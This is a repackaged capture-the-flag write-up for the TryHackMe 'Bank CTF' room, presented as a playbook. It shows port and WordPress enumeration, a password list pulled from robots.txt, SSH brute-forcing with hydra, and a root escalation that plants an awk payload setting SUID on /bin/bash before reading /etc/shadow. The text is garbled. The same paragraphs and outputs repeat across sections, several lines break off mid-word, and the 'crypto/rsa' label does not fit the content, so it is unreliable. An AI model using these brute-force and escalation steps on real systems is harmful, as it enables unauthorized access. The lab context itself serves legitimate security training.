# Bank CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-890FEAD5C09ABE49`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Bank-CTF/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Bank-CTF/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Bank CTF room, you'll learn: Basic enumeration, privilege escalation and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe Bank CTF room, you'll learn: Basic enumeration, privilege escalation and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Bank CTF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

nmap, gobuster, dirb, curl, wget, python, file, john, hydra

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Open Ports | Service 22 | OpenSSH 7.2p2 Ubuntu 80 | Apache httpd 2.4.18 ((Ubuntu))

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# export RHOSTS={target_ip}   
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 0051327d9e134b3ccc3ef416188ff0db (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDSHYhKKVSQzCUwjXZ9J7zIZYqSGsAeFlctjzq3bmSnGWV1uhgSbrxp/51LoiCCiIBFtJYrH/O+efxZe/1UH/t8qsRpniccmaQQ0vp3RWOfv9zFw6H1nwDPTGqNsn/zbZo7zEj08rD/DIdNamUobOjk4vp9XqBmTyAF9YIT3Lp0lEbxAaOtoog86Tq+rifY0A73Oj8z7jfeS+xofsXCFxuD651Fyv4QL+xfg/FgFAUFhHsnXl5YgcwNT5qk8l/TUI9nEuOhzF5LexUGa3ugMuM+L6ASX7NpjLmZaDP8rf+lKQRx6LuqYSu7ZOGGbdgF0RK+aE8LkvLlp8pUQWHKPJwL
|   256 c90447eab5e1301b4b36a149e24195ea (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2

### analysis: HTTP on Port 80

Adding a new host to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: Hmm... Seems nothing here. Let's view the source page: When we click the Check robot permission button, the HTML form action is go to http://*/robots.txt. Let's check out that robots.txt: It seems like it's a wordlist of passwords? Let's copy that for later use: Then clean that up via a python script: Now, let's use gobuster to enumerate hidden directories and files: Nice! Found hidden directory /wordpress

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# echo "$RHOSTS bankctf.thm" >> /etc/hosts

**Expected:** [ !! ]City Bank Site Under Construction[ !! ]

	

...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# wget http://bankctf.thm/robots.txt
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# gobuster dir -u http://bankctf.thm/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x txt,bak,html
[...]
/index.html           (Status: 200) [Size: 148]
/robots.txt           (Status: 200) [Size: 1043]
/wordpress            (Status: 301) [Size: 314] [--> http://bankctf.thm/wordpress/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# wpscan --url http://bankctf.thm/wordpress/ -e
[...]
[+] WordPress version 5.6.6 identified (Insecure, released on 2021-11-10).
 | Found By: Emoji Settings (Passive Detection)
 |  - http://bankctf.thm/wordpress/, Match: 'wp-includes\/js\/wp-emoji-release.min.js?ver=5.6.6'
 | Confirmed By: Meta Generator (Passive Detection)
 |  - http://bankctf.thm/wordpress/, Match: 'WordPress 5.6.6'
[...]
[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:01  (10 / 10) 100.00% Time: 00:00:01

[i] User(s) Identified

### analysis: HTTP on Port 80 (command 2)

Adding a new host to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: Hmm... Seems nothing here. Let's view the source page: When we click the Check robot permission button, the HTML form action is go to http://*/robots.txt. Let's check out that robots.txt: It seems like it's a wordlist of passwords? Let's copy that for later use: Then clean that up via a python script: Now, let's use gobuster to enumerate hidden directories and files: Nice! Found hidden directory /wordpress

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# curl http://bankctf.thm/robots.txt
 791021
 729826
 711523
 57fifty
 55403818 b
 51138295
 510102121 
 4911427237 
 32500000 
 3117548331
 26867147s
 23321
 230886 
 2300
 2131KM
 1loveu
 1looove
 1ianian
 1friends1
 1dadoz
 1983
 1923 
 123mango
 121212
 110786
 10022513
 0860776252 
 0841079575
 0839236891
 081088l
 08 22 0128
 0557862091
 026429328
 0188579722
 0125457423 
 0 0 0
  yara
  tania
  sonlymylove  
  ozkelo
  nisrina  
  nan  
  love
  kaitlynn4
  hrtrbr
  g3mm@
  d1a7n6h   
LiveHackLove666
cxz
cq90000
  c125263
  besinal
  b1tch3s  
  a842000
  JOSE  
  3879
  3199737  
  25  
  11  11
   saoly   
   rocij
   qaz
   nan852
   mihardcore  
   chinesa78
   anggandako
   95   
   667306   
   6530708   
   5184558   
   333   
   3197337
   1990   
   0124309682
   0123456789
   0109381602
   000
    you805
    no
    maka
    jupanu    
    ciocolatax
    angelica
    1990
    1111
     pepe
     markinh

**Expected:** [ !! ]City Bank Site Under Construction[ !! ]

	

...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# wget http://bankctf.thm/robots.txt
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# gobuster dir -u http://bankctf.thm/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x txt,bak,html
[...]
/index.html           (Status: 200) [Size: 148]
/robots.txt           (Status: 200) [Size: 1043]
/wordpress            (Status: 301) [Size: 314] [--> http://bankctf.thm/wordpress/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# wpscan --url http://bankctf.thm/wordpress/ -e
[...]
[+] WordPress version 5.6.6 identified (Insecure, released on 2021-11-10).
 | Found By: Emoji Settings (Passive Detection)
 |  - http://bankctf.thm/wordpress/, Match: 'wp-includes\/js\/wp-emoji-release.min.js?ver=5.6.6'
 | Confirmed By: Meta Generator (Passive Detection)
 |  - http://bankctf.thm/wordpress/, Match: 'WordPress 5.6.6'
[...]
[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:01  (10 / 10) 100.00% Time: 00:00:01

[i] User(s) Identified

### analysis: HTTP on Port 80 (command 3)

Adding a new host to /etc/hosts: (Optional, but it's a good practice to do so.) Home page: Hmm... Seems nothing here. Let's view the source page: When we click the Check robot permission button, the HTML form action is go to http://*/robots.txt. Let's check out that robots.txt: It seems like it's a wordlist of passwords? Let's copy that for later use: Then clean that up via a python script: Now, let's use gobuster to enumerate hidden directories and files: Nice! Found hidden directory /wordpress

```py
#!/usr/bin/env python3

def main():
    with open('./robots.txt', 'r') as fd:
        for line in fd:
            # Read all lines, remove extra space, and split newline character
            listCleanData = line.strip().split('\n')

            # Clean empty line
            if '' in listCleanData:
                pass
            else:
                with open('./clean_robots.txt', 'a') as fdWrite:
                    fdWrite.write(f'{listCleanData[0]}\n')

if __name__ == '__main__':
    main()
```

**Expected:** [ !! ]City Bank Site Under Construction[ !! ]

	

...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# wget http://bankctf.thm/robots.txt
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# gobuster dir -u http://bankctf.thm/ -w /usr/share/wordlists/dirb/common.txt -t 100 -x txt,bak,html
[...]
/index.html           (Status: 200) [Size: 148]
/robots.txt           (Status: 200) [Size: 1043]
/wordpress            (Status: 301) [Size: 314] [--> http://bankctf.thm/wordpress/]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# wpscan --url http://bankctf.thm/wordpress/ -e
[...]
[+] WordPress version 5.6.6 identified (Insecure, released on 2021-11-10).
 | Found By: Emoji Settings (Passive Detection)
 |  - http://bankctf.thm/wordpress/, Match: 'wp-includes\/js\/wp-emoji-release.min.js?ver=5.6.6'
 | Confirmed By: Meta Generator (Passive Detection)
 |  - http://bankctf.thm/wordpress/, Match: 'WordPress 5.6.6'
[...]
[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:01  (10 / 10) 100.00% Time: 00:00:01

[i] User(s) Identified

### exploitation: Initial Foothold

Since we found 2 users: patrick and manager, we can try to brute force SSH via hydra: Found patrick SSH password! Let's SSH into patrick: I'm user patrick!

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# echo "patrick\nmanager" > usernames.txt
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# hydra -L usernames.txt -P clean_robots.txt ssh://$RHOSTS 
[...]
[22][ssh] host: {target_ip}   login: patrick   password: <REDACTED_SECRET>
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# ssh patrick@$RHOSTS
patrick@{target_ip}'s password: 
<REDACTED_SECRET>
patrick@ubuntu:~$ whoami;hostname;id;ip a
patrick
ubuntu
uid=1000(patrick) gid=1000(patrick) groups=1000(patrick),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),114(lpadmin),115(sambashare)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 02:72:4d:ef:1b:1f brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0

### analysis: 2. patrick to root

In the patrick's home directory, we can find there is a hidden directory called .bank_work: Let's check it out: 0312_Dealer_Schedule: 0315_Dealer_Schedule: Nothing useful. No idea what that is. The script.sh is interesting: However, it's not world-readable, it's only readable, writable and executable by root. How about the bank directory? customer_names: Door_Code: Seems nothing. reminder directory? Hmm... After banging my head against the wall, I found the solution: Let's login as root! I'm roo

Documented artifact:
patrick@ubuntu:~/.bank_work/bank$ head -n 10 customer_names 
James
Mary
Robert
Patricia
John
Jennifer
Michael
Linda
David
Elizabeth

**Expected:** patrick@ubuntu:~$ ls -lah
total 32K
drwxr-xr-x 4 patrick patrick 4.0K Dec 28 20:54 .
drwxr-xr-x 4 root    root    4.0K Aug  4 14:16 ..
drwxr-xr-x 3 root    root    4.0K Aug  4 10:35 .bank_work
-rw------- 1 patrick patrick  296 Dec 28 20:54 .bash_history
-rw-r--r-- 1 patrick patrick  220 Jul 14 18:20 .bash_logout
-rw-r--r-- 1 patrick patrick 3.7K Jul 14 18:20 .bashrc
drwx------ 2 patrick patrick 4.0K Jul 14 18:21 .cache
-rw-r--r-- 1 patrick patrick  655 Jul 14 18:20 .profile
-rw-r--r-- 1 patrick patrick    0 Jul 14 18:22 .sudo_as_admin_successful
...
patrick@ubuntu:~$ cd .bank_work/
patrick@ubuntu:~/.bank_work$ ls -lah
total 44K
drwxr-xr-x 3 root    root    4.0K Aug  4 10:35 .
drwxr-xr-x 4 patrick patrick 4.0K Dec 28 20:54 ..
-rw-r--r-- 1 root    root    1.5K Jun 28  2022 0312_Dealer_Schedule
-rw-r--r-- 1 root    root    1.5K Jun 28  2022 0315_Dealer_Schedule
drwxr-xr-x 3 root    root    4.0K Aug  4 09:56 bank
-rw-r--r-- 1 root    root      42 Jun 28  2022 script1.awk
-rw-r--r-- 1 root    root      44 Jun 28  2022 script2.awk
-rw-r--r-- 1 root    root    1.0K Aug  4 10:09 .script2.awk.swp
-rw-r--r-- 1 root    root      45 Jun 28  2022 script.awk
-rw-r--r-- 1 root    root    1.0K Aug

### analysis: 2. patrick to root (command 2)

In the patrick's home directory, we can find there is a hidden directory called .bank_work: Let's check it out: 0312_Dealer_Schedule: 0315_Dealer_Schedule: Nothing useful. No idea what that is. The script.sh is interesting: However, it's not world-readable, it's only readable, writable and executable by root. How about the bank directory? customer_names: Door_Code: Seems nothing. reminder directory? Hmm... After banging my head against the wall, I found the solution: Let's login as root! I'm roo

Documented artifact:
patrick@ubuntu:~/.bank_work/bank$ head -n 10 Door_Code 
c
a
t
cc
ca
ct
ac
aa
at
tc

**Expected:** patrick@ubuntu:~$ ls -lah
total 32K
drwxr-xr-x 4 patrick patrick 4.0K Dec 28 20:54 .
drwxr-xr-x 4 root    root    4.0K Aug  4 14:16 ..
drwxr-xr-x 3 root    root    4.0K Aug  4 10:35 .bank_work
-rw------- 1 patrick patrick  296 Dec 28 20:54 .bash_history
-rw-r--r-- 1 patrick patrick  220 Jul 14 18:20 .bash_logout
-rw-r--r-- 1 patrick patrick 3.7K Jul 14 18:20 .bashrc
drwx------ 2 patrick patrick 4.0K Jul 14 18:21 .cache
-rw-r--r-- 1 patrick patrick  655 Jul 14 18:20 .profile
-rw-r--r-- 1 patrick patrick    0 Jul 14 18:22 .sudo_as_admin_successful
...
patrick@ubuntu:~$ cd .bank_work/
patrick@ubuntu:~/.bank_work$ ls -lah
total 44K
drwxr-xr-x 3 root    root    4.0K Aug  4 10:35 .
drwxr-xr-x 4 patrick patrick 4.0K Dec 28 20:54 ..
-rw-r--r-- 1 root    root    1.5K Jun 28  2022 0312_Dealer_Schedule
-rw-r--r-- 1 root    root    1.5K Jun 28  2022 0315_Dealer_Schedule
drwxr-xr-x 3 root    root    4.0K Aug  4 09:56 bank
-rw-r--r-- 1 root    root      42 Jun 28  2022 script1.awk
-rw-r--r-- 1 root    root      44 Jun 28  2022 script2.awk
-rw-r--r-- 1 root    root    1.0K Aug  4 10:09 .script2.awk.swp
-rw-r--r-- 1 root    root      45 Jun 28  2022 script.awk
-rw-r--r-- 1 root    root    1.0K Aug

### analysis: 2. patrick to root (command 3)

In the patrick's home directory, we can find there is a hidden directory called .bank_work: Let's check it out: 0312_Dealer_Schedule: 0315_Dealer_Schedule: Nothing useful. No idea what that is. The script.sh is interesting: However, it's not world-readable, it's only readable, writable and executable by root. How about the bank directory? customer_names: Door_Code: Seems nothing. reminder directory? Hmm... After banging my head against the wall, I found the solution: Let's login as root! I'm roo

Documented artifact:
patrick@ubuntu:~/.bank_work/bank/reminder$ cat message_for_cat 
Cat, I have temporarily changed my password to a wordcount.  
I need you to log in and find flag 6 on my account. 
Hurry up and gain access before I change my password back!

Use crunch to create a wordlist by solving these riddles:

Who can finish a book without finishing a sentence?

• Start with 6.	 
• Add the number that comes after 2.
• Subtract the number that comes before 5.	 
• Add 1.
• What number am I? 

_____________________

Use the answers to the riddle to fill in the blanks then 
run the command to generate a word list

crunch 1   

the word count of this output is my temporary password. 

Love always, 
root

PS: If you haven't figured out yet, there may be another way to get into my account.. maybe one of your sudo priveleges has a vulnerability?

**Expected:** patrick@ubuntu:~$ ls -lah
total 32K
drwxr-xr-x 4 patrick patrick 4.0K Dec 28 20:54 .
drwxr-xr-x 4 root    root    4.0K Aug  4 14:16 ..
drwxr-xr-x 3 root    root    4.0K Aug  4 10:35 .bank_work
-rw------- 1 patrick patrick  296 Dec 28 20:54 .bash_history
-rw-r--r-- 1 patrick patrick  220 Jul 14 18:20 .bash_logout
-rw-r--r-- 1 patrick patrick 3.7K Jul 14 18:20 .bashrc
drwx------ 2 patrick patrick 4.0K Jul 14 18:21 .cache
-rw-r--r-- 1 patrick patrick  655 Jul 14 18:20 .profile
-rw-r--r-- 1 patrick patrick    0 Jul 14 18:22 .sudo_as_admin_successful
...
patrick@ubuntu:~$ cd .bank_work/
patrick@ubuntu:~/.bank_work$ ls -lah
total 44K
drwxr-xr-x 3 root    root    4.0K Aug  4 10:35 .
drwxr-xr-x 4 patrick patrick 4.0K Dec 28 20:54 ..
-rw-r--r-- 1 root    root    1.5K Jun 28  2022 0312_Dealer_Schedule
-rw-r--r-- 1 root    root    1.5K Jun 28  2022 0315_Dealer_Schedule
drwxr-xr-x 3 root    root    4.0K Aug  4 09:56 bank
-rw-r--r-- 1 root    root      42 Jun 28  2022 script1.awk
-rw-r--r-- 1 root    root      44 Jun 28  2022 script2.awk
-rw-r--r-- 1 root    root    1.0K Aug  4 10:09 .script2.awk.swp
-rw-r--r-- 1 root    root      45 Jun 28  2022 script.awk
-rw-r--r-- 1 root    root    1.0K Aug

### analysis: 3. patrick to cat

Since we found a user called cat, let's brute force that account's password via hydra! Found it! Let's login as cat: Flag4:

```bash
cat@ubuntu:~$ cat flag4
<REDACTED_FLAG>
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# hydra -l 'cat' -P list.txt ssh://$RHOSTS
[...]
[22][ssh] host: {target_ip}   login: cat   password: <REDACTED_SECRET>
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Bank-CTF]
└─# ssh cat@$RHOSTS         
cat@{target_ip}'s password: 
<REDACTED_SECRET>
cat@ubuntu:~$ whoami;hostname;id;ip a
cat
ubuntu
uid=1001(cat) gid=1001(cat) groups=1001(cat)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 02:72:4d:ef:1b:1f brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::72:4dff:feef:1b1f/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: 3.5.5. cat to root

In user cat's sudo permission, we can run /home/patrick/.bank_work/script.sh as root without password. Let's run that script: Hmm... awk cannot open script.awk? What if I create a script.awk that will execute malicious OS command? In this Stackoverflow post, we can execute OS command via: Let's create a file called script.awk! What this awk script do is adding SUID sticky bit to /bin/bash, so that we can spawn a Bash shell with root permission. Let's trigger the payload! Confirm the payload work

```bash
cat@ubuntu:~$ sudo /home/patrick/.bank_work/script.sh
	~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

		***Hello, please enter the numerical hour
			for the time you want to investigate.
		***Followed by AM or PM
		***The Four digit date
		***And lastly the game.
	***These are the games:
BlackJack
Roullette
TexasHoldEm

Example:
8 AM 0310 BlackJack

 [!!]This is case sensitive.

~#8 AM 0310 BlackJack
~~~~~~~~~~~~~~~~~~~~~~~
awk: cannot open script.awk (No such file or directory)
~~~~~~~~~~~~~~~~~~~~~~~
```

**Expected:** bash-4.3# cat /etc/shadow
[...]
:x:<REDACTED_FLAG>

### analysis: 3.5.5. cat to root (command 2)

In user cat's sudo permission, we can run /home/patrick/.bank_work/script.sh as root without password. Let's run that script: Hmm... awk cannot open script.awk? What if I create a script.awk that will execute malicious OS command? In this Stackoverflow post, we can execute OS command via: Let's create a file called script.awk! What this awk script do is adding SUID sticky bit to /bin/bash, so that we can spawn a Bash shell with root permission. Let's trigger the payload! Confirm the payload work

```bash
cat@ubuntu:~$ nano script.awk
BEGIN{system("chmod +s /bin/bash")}
```

**Expected:** bash-4.3# cat /etc/shadow
[...]
:x:<REDACTED_FLAG>

### analysis: 3.5.5. cat to root (command 3)

In user cat's sudo permission, we can run /home/patrick/.bank_work/script.sh as root without password. Let's run that script: Hmm... awk cannot open script.awk? What if I create a script.awk that will execute malicious OS command? In this Stackoverflow post, we can execute OS command via: Let's create a file called script.awk! What this awk script do is adding SUID sticky bit to /bin/bash, so that we can spawn a Bash shell with root permission. Let's trigger the payload! Confirm the payload work

```bash
cat@ubuntu:~$ sudo /home/patrick/.bank_work/script.sh
	~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

		***Hello, please enter the numerical hour
			for the time you want to investigate.
		***Followed by AM or PM
		***The Four digit date
		***And lastly the game.
	***These are the games:
BlackJack
Roullette
TexasHoldEm

Example:
8 AM 0310 BlackJack

 [!!]This is case sensitive.

~#8 AM 0310 BlackJack
~~~~~~~~~~~~~~~~~~~~~~~
~~~~~~~~~~~~~~~~~~~~~~~
```

**Expected:** bash-4.3# cat /etc/shadow
[...]
:x:<REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Bank-CTF/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Bank-CTF/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
